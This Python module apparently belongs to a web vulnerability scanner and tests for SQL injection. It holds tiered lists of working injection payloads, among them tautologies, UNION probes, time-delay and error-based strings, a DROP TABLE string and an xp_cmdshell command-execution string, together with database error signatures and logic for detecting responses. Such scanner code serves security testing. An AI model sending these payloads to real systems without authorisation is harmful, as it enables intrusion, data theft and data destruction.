"""
SQL Injection Attack Module — Error-based, Time-based, and UNION-based detection.
"""
import time
from .base_attack import BaseAttack, AttackResult
from ..models import Severity, FindingSource


class SQLiAttack(BaseAttack):
    name = "sqli"
    display_name = "SQL Injection"
    cwe_id = "CWE-89"
    owasp_category = "A03:2021 Injection"
    finding_source = FindingSource.ATTACK_SQLI

    PAYLOADS = {
        "low": [
            "' OR '1'='1",
            "1' OR '1'='1' --",
            "' UNION SELECT NULL--",
            "1; DROP TABLE test--",
        ],
        "medium": [
            "' OR '1'='1",
            "1' OR '1'='1' --",
            "' UNION SELECT NULL--",
            "admin'--",
            "' OR 1=1--",
            '" OR "1"="1',
            "1' AND SLEEP(5)--",
            "1; WAITFOR DELAY '0:0:5'--",
            "' UNION SELECT 1,2,3--",
            "1' AND (SELECT 1 FROM(SELECT COUNT(*),CONCAT(0x7e,version(),0x7e,FLOOR(RAND(0)*2))x FROM INFORMATION_SCHEMA.tables GROUP BY x)a)--",
            "') OR ('1'='1",
            "1 AND 1=1",
            "1 AND 1=2",
        ],
        "high": [
            "' OR '1'='1",
            "1' OR '1'='1' --",
            "' UNION SELECT NULL--",
            "admin'--",
            "' OR 1=1--",
            "1' AND SLEEP(5)--",
            "1; WAITFOR DELAY '0:0:5'--",
            "' UNION SELECT 1,2,3--",
            "1' AND (SELECT 1 FROM(SELECT COUNT(*),CONCAT(0x7e,version(),0x7e,FLOOR(RAND(0)*2))x FROM INFORMATION_SCHEMA.tables GROUP BY x)a)--",
            "') OR ('1'='1",
            "1 OR 1=1",
            "' AND EXTRACTVALUE(1,CONCAT(0x7e,version()))--",
            "' AND UPDATEXML(1,CONCAT(0x7e,version()),1)--",
            "1' AND pg_sleep(5)--",
            "1' AND BENCHMARK(10000000,SHA1('test'))--",
            "1')) OR (('1'='1",
            "'; EXEC xp_cmdshell('dir');--",
            "1' UNION ALL SELECT NULL,NULL,NULL--",
            "%27%20OR%20%271%27%3D%271",
            "\\' OR \\'1\\'=\\'1",
        ],
    }

    # SQL error patterns that indicate vulnerability
    SQL_ERRORS = [
        # MySQL
        "you have an error in your sql syntax",
        "mysql_fetch", "mysql_query", "mysql_num_rows",
        "warning: mysql",
        # PostgreSQL
        "pg_query", "pg_exec", "pg_connect",
        "error: syntax error at or near",
        "unterminated quoted string",
        # SQLite
        "sqlite3.OperationalError", "sqlite_error",
        "near \"", "unrecognized token",
        # MSSQL
        "unclosed quotation mark",
        "microsoft ole db", "microsoft sql server",
        "incorrect syntax near", "mssql_query",
        # Oracle
        "ora-01756", "ora-00933", "ora-00921",
        "oracle error", "quoted string not properly terminated",
        # General
        "sql syntax", "sql error", "database error",
        "query failed", "syntax error",
        "invalid query", "odbc error",
    ]

    def get_payloads(self, mutation_level: str = "medium") -> list[str]:
        return self.PAYLOADS.get(mutation_level, self.PAYLOADS["medium"])

    def detect_vulnerability(self, result: AttackResult, payload: str) -> bool:
        """Detect SQLi through error messages or time-based techniques."""
        if not result.response_body and not result.response_time:
            return False

        body = result.response_body.lower()

        # Error-based detection
        for error in self.SQL_ERRORS:
            if error in body:
                result.evidence = f"SQL error in response: '{error}'"
                return True

        # Time-based detection
        if "SLEEP" in payload.upper() or "WAITFOR" in payload.upper() or "pg_sleep" in payload:
            if result.response_time > 4.5:
                result.evidence = f"Time-based SQLi: response took {result.response_time:.1f}s (threshold: 4.5s)"
                return True

        # UNION-based detection (response size anomaly)
        if "UNION" in payload.upper():
            # Check if response contains unexpected data patterns
            if result.response_code == 200 and len(result.response_body) > 1000:
                # Check for version() output or common DB info
                version_indicators = [
                    "mariadb", "mysql", "postgresql", "sqlite",
                    "microsoft sql server", "5.7.", "8.0.", "10.",
                ]
                for indicator in version_indicators:
                    if indicator in body:
                        result.evidence = f"UNION-based SQLi: database info leaked ({indicator})"
                        return True

        # Boolean-based detection
        if "1=1" in payload and result.response_code == 200:
            # This is a weak signal — check for content differences
            if "1=2" not in payload:
                pass  # would need baseline comparison

        # Stack trace / debug info leak
        if "traceback" in body or "exception" in body or "stack trace" in body:
            if any(kw in body for kw in ["query", "sql", "database", "select", "insert"]):
                result.evidence = "SQL-related error in stack trace"
                return True

        return False

    def _assess_severity(self, result: AttackResult) -> Severity:
        evidence = (result.evidence or "").lower()
        if "union" in evidence or "data leaked" in evidence:
            return Severity.CRITICAL
        if "time-based" in evidence:
            return Severity.HIGH
        if "error" in evidence:
            return Severity.HIGH
        return Severity.MEDIUM
